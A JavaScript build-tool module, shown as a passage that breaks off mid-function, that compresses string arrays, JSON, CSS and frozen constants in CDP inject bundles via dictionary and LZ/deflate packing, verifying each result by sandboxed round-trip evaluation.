/**
 * Constant packing, i18n/CSS/frozen-structure compression, UMD shell stripping,
 * and shared string-literal hoisting for agy-Sag CDP inject bundles.
 */
import crypto from 'node:crypto';
import vm from 'node:vm';
import {
  canStartPrivateIdentAt,
  compactCoreSource,
  createJsLexTracker,
  isCodeSpace,
  isIdentChar,
  isLineTerminator,
  isSpreadAt,
  readIdentUnitAt,
  readUnicodeIdentEscape,
} from './js-lexer.mjs';
import {
  buildDeflateDecoderSource,
  buildLzDecoderSource,
  compressWithDeflateAscii,
  compressWithLzAscii,
  deepEqualAcrossRealms,
  evalJsExprInSandbox,
  evalUmdModuleInSandbox,
  freezeParityEqual,
  inspectFreezeSpec,
  isHighSurrogate,
  isLowSurrogate,
  minifyStaticCss,
  sqEsc,
} from './lz-ascii.mjs';
import { minifyFactoryLocals } from './minify-locals.mjs';

function encodeInflatePreservingLiterals(text, infFn, protectLiterals) {
  const parts = [];
  let cursor = 0;
  while (cursor < text.length) {
    let hitIdx = -1;
    let hitLit = '';
    for (const lit of protectLiterals) {
      if (!lit) continue;
      const idx = text.indexOf(lit, cursor);
      if (idx !== -1 && (hitIdx === -1 || idx < hitIdx)) {
        hitIdx = idx;
        hitLit = lit;
      }
    }
    if (hitIdx === -1) {
      const tail = text.slice(cursor);
      const inf = tail.length > 64 ? compressWithDeflateAscii(tail) : null;
      parts.push(inf ? `${infFn}(${sqEsc(inf.encoded)})` : sqEsc(tail));
      break;
    }
    if (hitIdx > cursor) {
      const chunk = text.slice(cursor, hitIdx);
      const inf = chunk.length > 64 ? compressWithDeflateAscii(chunk) : null;
      parts.push(inf ? `${infFn}(${sqEsc(inf.encoded)})` : sqEsc(chunk));
    }
    parts.push(sqEsc(hitLit));
    cursor = hitIdx + hitLit.length;
  }
  const expr = parts.length === 1 ? parts[0] : `(${parts.join('+')})`;
  return { expr, prelude: buildDeflateDecoderSource(infFn) };
}

function encodePackedStringExpr(text, { lzFn = '', infFn = '', protectLiterals = [] } = {}) {
  const candidates = [];
  if (lzFn) {
    const lz = compressWithLzAscii(text, { protectLiterals });
    if (lz) {
      const expr = `${lzFn}(${sqEsc(lz.esc)},${sqEsc(lz.encoded)})`;
      if (protectLiterals.every((lit) => !text.includes(lit) || expr.includes(lit))) {
        candidates.push({ expr, prelude: buildLzDecoderSource(lzFn) });
      }
    }
  }
  if (infFn) {
    const needed = protectLiterals.filter((lit) => lit && text.includes(lit));
    if (needed.length === 0) {
      const inf = compressWithDeflateAscii(text);
      if (inf) {
        candidates.push({ expr: `${infFn}(${sqEsc(inf.encoded)})`, prelude: buildDeflateDecoderSource(infFn) });
      }
    } else {
      const seg = encodeInflatePreservingLiterals(text, infFn, needed);
      if (needed.every((lit) => seg.expr.includes(lit))) {
        candidates.push(seg);
      }
    }
  }
  if (!candidates.length) return null;
  candidates.sort((a, b) => Buffer.byteLength(a.expr, 'utf8') - Buffer.byteLength(b.expr, 'utf8'));
  return candidates[0];
}

const FREE_SYMBOL_RANGES = [
  [0x00a1, 0x00ff], // 2-byte UTF-8 (Latin-1 Supplement, 95 slots)
  [0x0100, 0x02ff], // 2-byte UTF-8 (Latin Extended-A/B + Spacing Modifiers, 512 slots)
  [0x0370, 0x03ff], // 2-byte UTF-8 (Greek/Coptic, 144 slots)
  [0x0400, 0x04ff], // 2-byte UTF-8 (Cyrillic, 256 slots; auto-skips chars present in rawText)
  [0x0500, 0x058f], // 2-byte UTF-8 (Cyrillic Supp + Armenian, 144 slots)
  [0x0590, 0x07bf], // 2-byte UTF-8 (Hebrew/Arabic/Syriac/Thaana, 560 slots)
  [0xe000, 0xf8ff], // 3-byte UTF-8 fallback (BMP Private Use Area)
];

function createFreeSymbolGenerator(text) {
  const used = new Set();
  for (let i = 0; i < text.length; i += 1) {
    used.add(text.charCodeAt(i));
  }
  let rangeIdx = 0;
  let curCode = FREE_SYMBOL_RANGES[0][0];
  return function nextFreeSymbol() {
    while (rangeIdx < FREE_SYMBOL_RANGES.length) {
      const [, end] = FREE_SYMBOL_RANGES[rangeIdx];
      while (curCode <= end) {
        const code = curCode;
        curCode += 1;
        if (!used.has(code)) {
          used.add(code);
          return String.fromCharCode(code);
        }
      }
      rangeIdx += 1;
      if (rangeIdx < FREE_SYMBOL_RANGES.length) {
        curCode = FREE_SYMBOL_RANGES[rangeIdx][0];
      }
    }
    return null;
  };
}

export function encodeDictLiteral(dict) {
  const joined = dict.join('');
  const sepCandidates = ['~', '^', '`', '|', '¦', '§', '¤', '¬', '¶', '¿', '\u00a6', '\u00a7'];
  const sep = sepCandidates.find((ch) => !joined.includes(ch));
  const arrSrc = `[${dict.map(sqEsc).join(',')}]`;
  if (!sep) return arrSrc;
  const splitSrc = `${sqEsc(dict.join(sep))}.split(${sqEsc(sep)})`;
  return Buffer.byteLength(splitSrc, 'utf8') < Buffer.byteLength(arrSrc, 'utf8') ? splitSrc : arrSrc;
}

function collectBpeNgramCandidates(text, { minOccurrences = 3, maxCount = 420, symBytes = 2, skipToken = null } = {}) {
  const freq = new Map();
  const len = text.length;
  for (let n = 11; n >= 2; n -= 1) {
    const step = 1;
    for (let i = 0; i <= len - n; i += step) {
      const tok = text.slice(i, i + n);
      if (isLowSurrogate(tok.charCodeAt(0)) || isHighSurrogate(tok.charCodeAt(tok.length - 1))) continue;
      if (skipToken && skipToken(tok)) continue;
      freq.set(tok, (freq.get(tok) || 0) + 1);
    }
  }
  const out = [];
  for (const [tok, cnt] of freq.entries()) {
    if (cnt < minOccurrences) continue;
    const tb = Buffer.byteLength(tok, 'utf8');
    if (tb <= symBytes) continue;
    const gain = (cnt - 1) * (tb - symBytes) - 4;
    if (gain > 4) out.push({ tok, cnt, gain });
  }
  return out.sort((a, b) => b.gain - a.gain || b.tok.length - a.tok.length).slice(0, maxCount);
}

function compressWithFreeSymbols(rawText, candidates, { minOccurrences = 2, entryOverhead = 3, bpePasses = 1, skipBpeToken = null } = {}) {
  const nextSym = createFreeSymbolGenerator(rawText);
  let packed = rawText;
  const dict = [];
  const syms = [];
  let pendingSym = null;

  const applyList = (list, minOcc) => {
    for (const { tok } of list) {
      const sym = pendingSym || nextSym();
      if (!sym) break;
      pendingSym = sym;
      const symBytes = Buffer.byteLength(sym, 'utf8');
      const tokBytes = Buffer.byteLength(tok, 'utf8');
      if (tokBytes <= symBytes) continue;
      const parts = packed.split(tok);
      const occurrences = parts.length - 1;
      if (
        occurrences >= minOcc &&
        occurrences * (tokBytes - symBytes) > tokBytes + symBytes + entryOverhead
      ) {
        packed = parts.join(sym);
        dict.push(tok);
        syms.push(sym);
        pendingSym = null;
      }
    }
  };

  applyList(candidates, minOccurrences);

  // Optional BPE-style second pass over already-compressed text (zero extra decoder overhead)
  for (let pass = 0; pass < bpePasses; pass += 1) {
    const extra = collectBpeNgramCandidates(packed, { minOccurrences: 3, maxCount: 1000, skipToken: skipBpeToken });
    if (!extra.length) break;
    const prevLen = dict.length;
    applyList(extra, 3);
    if (dict.length === prevLen) break;
  }

  if (!dict.length) return null;
  let check = packed;
  for (let i = dict.length - 1; i >= 0; i -= 1) {
    check = check.split(syms[i]).join(dict[i]);
  }
  if (check !== rawText) return null;
  return { k: syms.join(''), d: dict, s: packed };
}

function findTemplateConstRange(code, constName) {
  const marker = `const ${constName}=`;
  const start = code.indexOf(marker);
  if (start < 0) return null;
  let exprStart = start + marker.length;
  while (exprStart < code.length && (code[exprStart] === ' ' || code[exprStart] === '\t')) {
    exprStart += 1;
  }
  if (code[exprStart] !== '`') return null;
  let i = exprStart + 1;
  while (i < code.length) {
    const c = code[i];
    if (c === '\\' && i + 1 < code.length) {
      i += 2;
      continue;
    }
    if (c === '$' && code[i + 1] === '{') {
      // Dynamic template literal: refuse static CSS compaction
      return null;
    }
    if (c === '`') {
      let exprEnd = i + 1;
      if (code.startsWith('.trim()', exprEnd)) {
        exprEnd += '.trim()'.length;
      }
      return { exprStart, exprEnd };
    }
    i += 1;
  }
  return null;
}

function collectPatternCandidates(text, patterns, { minGain = 8, maxCount = 512, symBytes = 2 } = {}) {
  const freq = new Map();
  for (const re of patterns) {
    re.lastIndex = 0;
    let m;
    while ((m = re.exec(text)) !== null) {
      const tok = m[0];
      if (!tok) {
        re.lastIndex += 1;
        continue;
      }
      freq.set(tok, (freq.get(tok) || 0) + 1);
    }
  }
  return Array.from(freq.entries())
    .map(([tok, cnt]) => ({ tok, cnt, gain: (cnt - 1) * (Buffer.byteLength(tok, 'utf8') - symBytes) - 6 }))
    .filter((x) => x.gain > minGain)
    .sort((a, b) => b.gain - a.gain || b.tok.length - a.tok.length)
    .slice(0, maxCount);
}

export function packExtExactLossless(exactObj) {
  const rawJson = JSON.stringify(exactObj || {});
  const candidates = collectPatternCandidates(
    rawJson,
    [
      /":"[A-Za-zА-Яа-яЁё0-9_-]{3,20}/g,
      /","[A-Za-z0-9_-]{3,20}/g,
      /[A-Za-zА-Яа-яЁё0-9_-]{4,28}/g,
      /[\u4e00-\u9fff\u3040-\u30ff\uac00-\ud7af]{2,6}/g,
      /[A-Za-zА-Яа-яЁё]{3,16} [A-Za-zА-Яа-яЁё]{3,16}/g,
    ],
    { minGain: 18, maxCount: 600 }
  );

  return compressWithFreeSymbols(rawJson, candidates, { minOccurrences: 3, entryOverhead: 8 });
}

function findDelimitedConstRange(code, constName, openCh, closeCh) {
  const marker = `const ${constName}=`;
  const start = code.indexOf(marker);
  if (start < 0) return null;
  const valStart = start + marker.length;
  if (code[valStart] !== openCh) return null;
  let depth = 0;
  let quote = '';
  let valEnd = -1;
  for (let i = valStart; i < code.length; i += 1) {
    const c = code[i];
    if (quote) {
      if (c === '\\') { i += 1; continue; }
      if (c === quote) quote = '';
      continue;
    }
    if (c === "'" || c === '"') { quote = c; continue; }
    if (c === openCh) depth += 1;
    else if (c === closeCh) {
      depth -= 1;
      if (depth === 0) { valEnd = i + 1; break; }
    }
  }
  return valEnd < 0 ? null : { start, valStart, valEnd };
}

export function packStringArrayConst(code, constName, { allow2D = true, lzFn = '', infFn = '', tryTranspose = false } = {}) {
  const range = findDelimitedConstRange(code, constName, '[', ']');
  if (!range) return code;
  const { valStart: arrStart, valEnd: arrEnd } = range;

  let parsed;
  try {
    parsed = evalJsExprInSandbox(code.slice(arrStart, arrEnd));
  } catch {
    return code;
  }
  if (
    !allow2D ||
    !Array.isArray(parsed) ||
    !parsed.length ||
    !parsed.every((row) => Array.isArray(row) && row.every((cell) => typeof cell === 'string'))
  ) {
    return code;
  }

  // Pick two separators guaranteed absent from parsed cells (prefer 1-byte ASCII, fallback to 2-byte ¦/§/¤/¬)
  const sepCandidates = ['~', '^', '`', '|', '¦', '§', '¤', '¬', '¶', '¿', '\u001e', '\u001f'];
  const allText = parsed.map((r) => r.join('')).join('');
  const freeSeps = sepCandidates.filter((ch) => !allText.includes(ch));
  if (freeSeps.length < 2) return code;
  const colSep = freeSeps[0];
  const rowSep = freeSeps[1];
  const flat = parsed.map((row) => row.join(colSep)).join(rowSep);

  let bestReplacement = null;
  let bestBytes = Buffer.byteLength(code.slice(arrStart, arrEnd), 'utf8');

  // Candidate 1: original BPE over row-major flat table
  const candidates = collectPatternCandidates(
    flat,
    [
      /[\u4e00-\u9fff]{2,6}/g,
      /[\u3040-\u30ff\u4e00-\u9fff]{2,6}/g,
      /[\uac00-\ud7af]{2,6}/g,
      /[A-Za-zА-Яа-яЁёÀ-ÿ0-9_-]{4,28}/g,
      /[A-Za-zÀ-ÿА-Яа-яЁё]{3,14} [A-Za-zÀ-ÿА-Яа-яЁё]{3,14}/g,
    ],
    { minGain: 8, maxCount: 600 }
  );

  const compressed = compressWithFreeSymbols(flat, candidates, { minOccurrences: 2, entryOverhead: 3, bpePasses: 5 });
  const bpeExpr = compressed
    ? `(()=>{const _k=${sqEsc(compressed.k)},_d=${encodeDictLiteral(compressed.d)};let _s=${sqEsc(compressed.s)};for(let i=_d.length-1;i>=0;i--)_s=_s.split(_k[i]).join(_d[i]);return _s.split(${sqEsc(rowSep)}).map(r=>r.split(${sqEsc(colSep)}));})()`
    : `${sqEsc(flat)}.split(${sqEsc(rowSep)}).map(r=>r.split(${sqEsc(colSep)}))`;
  try {
    if (deepEqualAcrossRealms(evalJsExprInSandbox(bpeExpr), parsed)) {
      const b = Buffer.byteLength(bpeExpr, 'utf8');
      if (b < bestBytes) { bestBytes = b; bestReplacement = bpeExpr; }
    }
  } catch {}

  // Candidate 2: LZ-ASCII or Sync-Inflate over row-major & optional column-transposed layout (clusters same-language terms together)
  if (lzFn || infFn) {
    const rowPack = encodePackedStringExpr(flat, { lzFn, infFn });
    if (rowPack) {
      const expr = `${rowPack.expr}.split(${sqEsc(rowSep)}).map(r=>r.split(${sqEsc(colSep)}))`;
      try {
        if (deepEqualAcrossRealms(evalJsExprInSandbox(expr, rowPack.prelude), parsed)) {
          const b = Buffer.byteLength(expr, 'utf8');
          if (b < bestBytes) { bestBytes = b; bestReplacement = expr; }
        }
      } catch {}
    }

    const colCount = parsed[0]?.length || 0;
    if (tryTranspose && colCount > 1 && parsed.every((r) => r.length === colCount)) {
      const transCols = [];
      for (let c = 0; c < colCount; c += 1) {
        transCols.push(parsed.map((r) => r[c]).join(colSep));
      }
      const transFlat = transCols.join(rowSep);
      const colPack = encodePackedStringExpr(transFlat, { lzFn, infFn });
      if (colPack) {
        const expr = `(()=>{const _c=${colPack.expr}.split(${sqEsc(rowSep)}).map(s=>s.split(${sqEsc(colSep)})),_r=[];for(let i=0;i<_c[0].length;i++){const row=[];for(let j=0;j<_c.length;j++)row.push(_c[j][i]);_r.push(row);}return _r;})()`;
        try {
          if (deepEqualAcrossRealms(evalJsExprInSandbox(expr, colPack.prelude), parsed)) {
            const b = Buffer.byteLength(expr, 'utf8');
            if (b < bestBytes) { bestBytes = b; bestReplacement = expr; }
          }
        } catch {}
      }
    }
  }

  if (!bestReplacement) return code;
  return code.slice(0, arrStart) + bestReplacement + code.slice(arrEnd);
}

export function packHostI18nExactRows(code, { lzFn = '', infFn = '' } = {}) {
  let out = packStringArrayConst(code, 'EXACT_ROWS', { lzFn, infFn, tryTranspose: true });
  out = packStringArrayConst(out, 'PATTERN_ROWS', { lzFn, infFn, tryTranspose: true });
  return out;
}

export function packStaticJsonConst(code, constName, obj, bpePasses = 5) {
  if (!obj || typeof obj !== 'object') return code;
  const range = findDelimitedConstRange(code, constName, '{', '}');
  if (!range) return code;
  const { valStart: objStart, valEnd: objEnd } = range;
  const rawJson = JSON.stringify(obj);
  const candidates = collectPatternCandidates(
    rawJson,
    [
      /","[A-Za-z0-9_]{3,32}":"/g,
      /"[A-Za-z0-9_]{4,32}":/g,
      /[\u4e00-\u9fff]{2,6}/g,
      /[\u3040-\u30ff\u4e00-\u9fff]{2,6}/g,
      /[\uac00-\ud7af]{2,6}/g,
      /[A-Za-zÀ-ÿА-Яа-яЁё0-9_-]{4,28}/g,
      /[A-Za-zÀ-ÿ]{3,14} [A-Za-zÀ-ÿ]{3,14}/g,
    ],
    { minGain: 6, maxCount: 640 }
  );

  const compressed = compressWithFreeSymbols(rawJson, candidates, { minOccurrences: 2, entryOverhead: 3, bpePasses });
  if (!compressed) return code;

  const dictSrc = encodeDictLiteral(compressed.d);
  const replacement = `(()=>{const _k=${sqEsc(compressed.k)},_d=${dictSrc};let _s=${sqEsc(compressed.s)};for(let i=_d.length-1;i>=0;i--)_s=_s.split(_k[i]).join(_d[i]);return JSON.parse(_s);})()`;

  try {
    const restored = evalJsExprInSandbox(replacement);
    if (!deepEqualAcrossRealms(restored, obj)) return code;
  } catch {
    return code;
  }

  if (Buffer.byteLength(replacement, 'utf8') >= Buffer.byteLength(code.slice(objStart, objEnd), 'utf8')) return code;
  return code.slice(0, objStart) + replacement + code.slice(objEnd);
}

export function packStaticCssConstInCode(code, constName, { useDict = false, runtimeCss = null, lzFn = '', infFn = '', protectLiterals = [] } = {}) {
  const range = findTemplateConstRange(code, constName);
  if (!range) return code;
  let origCss = runtimeCss;
  if (typeof origCss !== 'string') {
    try {
      const evaluated = evalJsExprInSandbox(code.slice(range.exprStart, range.exprEnd));
      if (typeof evaluated !== 'string') return code;
      origCss = evaluated;
    } catch {
      return code;
    }
  }
  const min = minifyStaticCss(origCss);
  let replacement = sqEsc(min);
  let bestPrelude = '';

  if (useDict) {
    const candidates = collectPatternCandidates(
      min,
      [
        /[a-z-]{4,24}:[^;{}]{4,40};/g,
        /color-mix\(in srgb,var\(--[a-z0-9-]{3,28}[^)]{0,32}\)/g,
        /var\(--[a-z0-9-]{3,32}(?:,[^)]{1,28})?\)/g,
        /\.ag-(?:sag|sg)-[a-z0-9-]+/g,
        /rgba\(\d+,\d+,\d+,[^)]+\)/g,
        /[a-z-]{5,28}:/g,
        /!important;/g,
      ],
      { minGain: 6, maxCount: 512 }
    );

    const compressed = compressWithFreeSymbols(min, candidates, {
      minOccurrences: 2,
      entryOverhead: 3,
      bpePasses: 3,
      skipBpeToken: (tok) => /[+()%01]|cal|alc|px/i.test(tok),
    });
    if (compressed) {
      const dictSrc = encodeDictLiteral(compressed.d);
      const dictExpr = `(()=>{const _k=${sqEsc(compressed.k)},_d=${dictSrc};let _s=${sqEsc(compressed.s)};for(let i=_d.length-1;i>=0;i--)_s=_s.split(_k[i]).join(_d[i]);return _s;})()`;
      if (Buffer.byteLength(dictExpr, 'utf8') < Buffer.byteLength(replacement, 'utf8')) {
        replacement = dictExpr;
      }
    }
  }

  if (lzFn || infFn) {
    const packedCss = encodePackedStringExpr(min, { lzFn, infFn, protectLiterals });
    if (packedCss && Buffer.byteLength(packedCss.expr, 'utf8') < Buffer.byteLength(replacement, 'utf8')) {
      try {
        if (evalJsExprInSandbox(packedCss.expr, packedCss.prelude) === min) {
          replacement = packedCss.expr;
          bestPrelude = packedCss.prelude;
        }
      } catch {}
    }
  }

  try {
    const restored = evalJsExprInSandbox(replacement, bestPrelude);
    if (restored !== min) return code;
  } catch {
    return code;
  }

  if (Buffer.byteLength(replacement, 'utf8') >= Buffer.byteLength(code.slice(range.exprStart, range.exprEnd), 'utf8')) {
    return code;
  }
  return code.slice(0, range.exprStart) + replacement + code.slice(range.exprEnd);
}

function findFrozenConstRange(code, constName) {
  const prefixes = [
    `const ${constName}=Object.freeze(`,
    `const ${constName}=mkMap(`,
    `const ${constName}=[`,
    `const ${constName}={`,
  ];
  let start = -1;
  let exprStart = -1;
  let openCh = '';
  let closeCh = '';
  for (const p of prefixes) {
    const idx = code.indexOf(p);
    if (idx >= 0) {
      start = idx;
      exprStart = idx + `const ${constName}=`.length;
      if (p.endsWith('[')) { openCh = '['; closeCh = ']'; }
      else if (p.endsWith('{')) { openCh = '{'; closeCh = '}'; }
      else { openCh = '('; closeCh = ')'; }
      break;
    }
  }
  if (start < 0) return null;
  const openPos = code.indexOf(openCh, exprStart);
  if (openPos < 0) return null;
  const lex = createJsLexTracker();
  let mode = 'code';
  let inRegexClass = false;
  const tplStack = [];
  let depth = 0;
  let exprEnd = -1;
  for (let i = openPos; i < code.length; i += 1) {
    const c = code[i];
    const next = i + 1 < code.length ? code[i + 1] : '';
    if (mode === 'sq' || mode === 'dq') {
      if (c === '\\' && i + 1 < code.length) { i += 1; continue; }
      if ((mode === 'sq' && c === "'") || (mode === 'dq' && c === '"')) { mode = 'code'; lex.markExprEnd(c); }
      continue;
    }
    if (mode === 'regex') {
      if (c === '\\' && i + 1 < code.length) { i += 1; continue; }
      if (c === '[' && !inRegexClass) inRegexClass = true;
      else if (c === ']' && inRegexClass) inRegexClass = false;
      else if (c === '/' && !inRegexClass) { mode = 'code'; lex.markExprEnd(')'); }
      continue;
    }
    if (mode === 'tpl') {
      if (c === '\\' && i + 1 < code.length) { i += 1; continue; }
      if (c === '$' && next === '{') {
        i += 1;
        tplStack.push(1);
        depth += 1;
        mode = 'code';
        lex.onPunct('{', i);
        continue;
      }
      if (c === '`') { mode = 'code'; lex.markExprEnd(')'); }
      continue;
    }
    if (c === "'" || c === '"') { lex.beginStringLiteral(); mode = c === "'" ? 'sq' : 'dq'; continue; }
    if (c === '`') { mode = 'tpl'; continue; }
    if (c === '/' && lex.canStartRegex()) { mode = 'regex'; inRegexClass = false; continue; }
    if (c === '}' && tplStack.length > 0) {
      tplStack[tplStack.length - 1] -= 1;
      depth -= 1;
      if (tplStack[tplStack.length - 1] === 0) { tplStack.pop(); mode = 'tpl'; continue; }
    }
    if (c === openCh) depth += 1;
    else if (c === closeCh) {
      depth -= 1;
      if (depth === 0) { exprEnd = i + 1; break; }
    }
    if (isIdentChar(c)) {
      lex.state.curIdent += c;
      lex.flushIdent();
    } else if (!isCodeSpace(c) && !isLineTerminator(c)) {
      lex.onPunct(c, i);
    }
  }
  return exprEnd < 0 ? null : { name: constName, start, exprStart, exprEnd };
}

export function packFrozenGroupConst(code, constNames, runtimeMap = {}, { lzFn = '', infFn = '', deepFreeze = true, dropDeadConsts = [], constPrelude = '' } = {}) {
  if ((!lzFn && !infFn) || !Array.isArray(constNames) || constNames.length < 2) return code;
  const ranges = [];
  const data = {};
  const freezeSpecs = {};
  for (const name of constNames) {
    const r = findFrozenConstRange(code, name);
    if (!r) continue;
    let val = runtimeMap?.[name];
    if (val === undefined || val === null) {
      try {
        val = evalJsExprInSandbox(code.slice(r.exprStart, r.exprEnd), constPrelude);
      } catch {
        continue;
      }
    }
    try {
      const jsonCheck = JSON.parse(JSON.stringify(val));
      if (!deepEqualAcrossRealms(jsonCheck, val)) continue;
    } catch {
      continue;
    }
    ranges.push(r);
    data[name] = val;
    freezeSpecs[name] = deepFreeze ? inspectFreezeSpec(val) : { mode: 'none', paths: [] };
  }
  if (ranges.length < 2) return code;
  const rawJson = JSON.stringify(data);
  const packedJson = encodePackedStringExpr(rawJson, { lzFn, infFn });
  if (!packedJson) return code;

  const deepNames = ranges.map((r) => r.name).filter((n) => freezeSpecs[n]?.mode === 'deep');
  const arr2Names = ranges.map((r) => r.name).filter((n) => freezeSpecs[n]?.mode === 'array2');
  const shallowNames = ranges.map((r) => r.name).filter((n) => freezeSpecs[n]?.mode === 'shallow');
  const pathEntries = ranges
    .map((r) => [r.name, freezeSpecs[r.name]])
    .filter(([, spec]) => spec?.mode === 'paths' && spec.paths.length > 0);

  const steps = [`const d=JSON.parse(${packedJson.expr});`];
  if (deepNames.length > 0) {
    steps.push(
      deepNames.length === ranges.length
        ? `const _f=v=>{if(v&&typeof v==='object'&&!Object.isFrozen(v)){Object.freeze(v);for(const k of Object.keys(v))_f(v[k]);}return v;};for(const k of Object.keys(d))_f(d[k]);`
        : `const _f=v=>{if(v&&typeof v==='object'&&!Object.isFrozen(v)){Object.freeze(v);for(const k of Object.keys(v))_f(v[k]);}return v;};for(const k of ${JSON.stringify(deepNames)})_f(d[k]);`
    );
  }
  if (arr2Names.length > 0) {
    steps.push(
      `for(const k of ${JSON.stringify(arr2Names)})d[k]=Object.freeze(d[k].map(x=>x&&typeof x==='object'?Object.freeze(x):x));`
    );
  }
  if (shallowNames.length > 0) {
    steps.push(`for(const k of ${JSON.stringify(shallowNames)})Object.freeze(d[k]);`);
  }
  if (pathEntries.length > 0) {
    const pathTable = pathEntries.flatMap(([name, spec]) => spec.paths.map((p) => [name, ...p]));
    steps.push(
      `for(const p of ${JSON.stringify(pathTable)}){let cur=d;for(let i=0;i<p.length&&cur&&typeof cur==='object';i++)cur=Object.prototype.hasOwnProperty.call(cur,p[i])?cur[p[i]]:null;if(cur&&typeof cur==='object')Object.freeze(cur);}`
    );
  }
  steps.push('return d;');
  const initExpr = `const _sagFg=(()=>{${steps.join('')}})();`;

  const patches = [];
  const sortedAsc = [...ranges].sort((a, b) => a.start - b.start);
  const firstStart = sortedAsc[0].start;
  for (const r of ranges) {
    patches.push({ start: r.exprStart, end: r.exprEnd, text: `_sagFg.${r.name}` });
  }
  for (const deadName of dropDeadConsts) {
    const dr = findFrozenConstRange(code, deadName);
    if (dr) patches.push({ start: dr.exprStart, end: dr.exprEnd, text: '[]' });
  }

  let out = code;
  let adjustedFirstStart = firstStart;
  for (const p of patches.sort((a, b) => b.start - a.start)) {
    out = out.slice(0, p.start) + p.text + out.slice(p.end);
    if (p.start < firstStart) {
      adjustedFirstStart += p.text.length - (p.end - p.start);
    }
  }
  out = out.slice(0, adjustedFirstStart) + initExpr + out.slice(adjustedFirstStart);

  if (Buffer.byteLength(out, 'utf8') >= Buffer.byteLength(code, 'utf8')) return code;
  try {
    const origMod = evalUmdModuleInSandbox(code);
    const probeRes = evalUmdModuleInSandbox(out, packedJson.prelude, { probePrototype: true });
    if (!probeRes?.protoClean) return code;
    const nextMod = probeRes.exports;
    // Also check exact init expression values + freeze parity for unexported constants
    const fgCheck = evalJsExprInSandbox(`(()=>{${initExpr}return _sagFg;})()`, packedJson.prelude);
    for (const r of ranges) {
      if (!deepEqualAcrossRealms(fgCheck?.[r.name], data[r.name])) return code;
      if (!freezeParityEqual(fgCheck?.[r.name], data[r.name])) return code;
      if (origMod[r.name] !== undefined) {
        if (!deepEqualAcrossRealms(nextMod[r.name], origMod[r.name])) return code;
        if (!freezeParityEqual(nextMod[r.name], origMod[r.name])) return code;
      }
    }
    for (const k of Object.keys(origMod)) {
      if (typeof origMod[k] === 'function') continue;
      if (!deepEqualAcrossRealms(nextMod[k], origMod[k])) return code;
      if (!freezeParityEqual(nextMod[k], origMod[k])) return code;
    }
  } catch {
    return code;
  }
  return out;
}

function findObjectFreezeRange(code, constName, requireArrayPrefix = false) {
  const marker = `const ${constName}=Object.freeze(${requireArrayPrefix ? '[' : ''}`;
  const start = code.indexOf(marker);
  if (start < 0) return null;
  const exprStart = start + `const ${constName}=`.length;
  const callOpen = exprStart + 'Object.freeze'.length;
  let depth = 0;
  let quote = '';
  let exprEnd = -1;
  for (let i = callOpen; i < code.length; i += 1) {
    const c = code[i];
    if (quote) {
      if (c === '\\') { i += 1; continue; }
      if (c === quote) quote = '';
      continue;
    }
    if (c === "'" || c === '"') { quote = c; continue; }
    if (c === '(') depth += 1;
    else if (c === ')') {
      depth -= 1;
      if (depth === 0) { exprEnd = i + 1; break; }
    }
  }
  return exprEnd < 0 ? null : { exprStart, exprEnd };
}

export function packFrozenArrayConst(code, constName) {
  const range = findObjectFreezeRange(code, constName, true);
  if (!range) return code;
  const { exprStart, exprEnd } = range;

  let origArr;
  try {
    origArr = evalJsExprInSandbox(code.slice(exprStart, exprEnd));
  } catch {
    return code;
  }
  if (!Array.isArray(origArr) || !origArr.length) return code;
  const rawJson = JSON.stringify(origArr);
  try {
    if (!deepEqualAcrossRealms(JSON.parse(rawJson), origArr)) return code;
  } catch {
    return code;
  }

  const candidates = collectPatternCandidates(
    rawJson,
    [
      /","[A-Za-z0-9_]{3,24}":"/g,
      /"[A-Za-z0-9_]{3,24}":/g,
      /[\u4e00-\u9fff]{2,6}/g,
      /[A-Za-z0-9_-]{4,28}/g,
      /[A-Za-z]{3,14} [A-Za-z]{3,14}/g,
    ],
    { minGain: 6, maxCount: 384 }
  );
  const compressed = compressWithFreeSymbols(rawJson, candidates, { minOccurrences: 2, entryOverhead: 3, bpePasses: 2 });
  if (!compressed) return code;

  const dictSrc = encodeDictLiteral(compressed.d);
  const replacement = `Object.freeze((()=>{const _k=${sqEsc(compressed.k)},_d=${dictSrc};let _s=${sqEsc(compressed.s)};for(let i=_d.length-1;i>=0;i--)_s=_s.split(_k[i]).join(_d[i]);return JSON.parse(_s).map(Object.freeze);})())`;

  try {
    const restored = evalJsExprInSandbox(replacement);
    if (!deepEqualAcrossRealms(restored, origArr)) return code;
  } catch {
    return code;
  }

  if (Buffer.byteLength(replacement, 'utf8') >= Buffer.byteLength(code.slice(exprStart, exprEnd), 'utf8')) return code;
  return code.slice(0, exprStart) + replacement + code.slice(exprEnd);
}

export function packFrozenObjectConst(code, constName, runtimeObj = null) {
  const range = findObjectFreezeRange(code, constName, false);
  if (!range) return code;
  const { exprStart, exprEnd } = range;

  let origObj = runtimeObj;
  if (!origObj || typeof origObj !== 'object' || Array.isArray(origObj)) {
    try {
      origObj = evalJsExprInSandbox(code.slice(exprStart, exprEnd));
    } catch {
      return code;
    }
  }
  if (!origObj || typeof origObj !== 'object' || Array.isArray(origObj)) return code;
  const rawJson = JSON.stringify(origObj);
  try {
    if (!deepEqualAcrossRealms(JSON.parse(rawJson), origObj)) return code;
  } catch {
    return code;
  }

  const candidates = collectPatternCandidates(
    rawJson,
    [
      /","[A-Za-z0-9_-]{3,28}":"/g,
      /"[A-Za-z0-9_-]{3,28}":/g,
      /#[0-9a-fA-F]{6}/g,
      /rgba\([^)]{4,28}\)/g,
      /[A-Za-z0-9_-]{4,28}/g,
    ],
    { minGain: 4, maxCount: 384 }
  );
  const compressed = compressWithFreeSymbols(rawJson, candidates, { minOccurrences: 2, entryOverhead: 3, bpePasses: 2 });
  let replacement;
  if (compressed) {
    const dictSrc = encodeDictLiteral(compressed.d);
    replacement = `(()=>{const _f=v=>{if(v&&typeof v==='object'&&!Object.isFrozen(v)){Object.freeze(v);const ks=Object.keys(v);for(let i=0;i<ks.length;i++)_f(v[ks[i]]);}return v;},_k=${sqEsc(compressed.k)},_d=${dictSrc};let _s=${sqEsc(compressed.s)};for(let i=_d.length-1;i>=0;i--)_s=_s.split(_k[i]).join(_d[i]);return _f(JSON.parse(_s));})()`;
  } else {
    replacement = `(()=>{const _f=v=>{if(v&&typeof v==='object'&&!Object.isFrozen(v)){Object.freeze(v);const ks=Object.keys(v);for(let i=0;i<ks.length;i++)_f(v[ks[i]]);}return v;};return _f(JSON.parse(${sqEsc(rawJson)}));})()`;
  }

  try {
    const restored = evalJsExprInSandbox(replacement);
    if (!deepEqualAcrossRealms(restored, origObj)) return code;
  } catch {
    return code;
  }

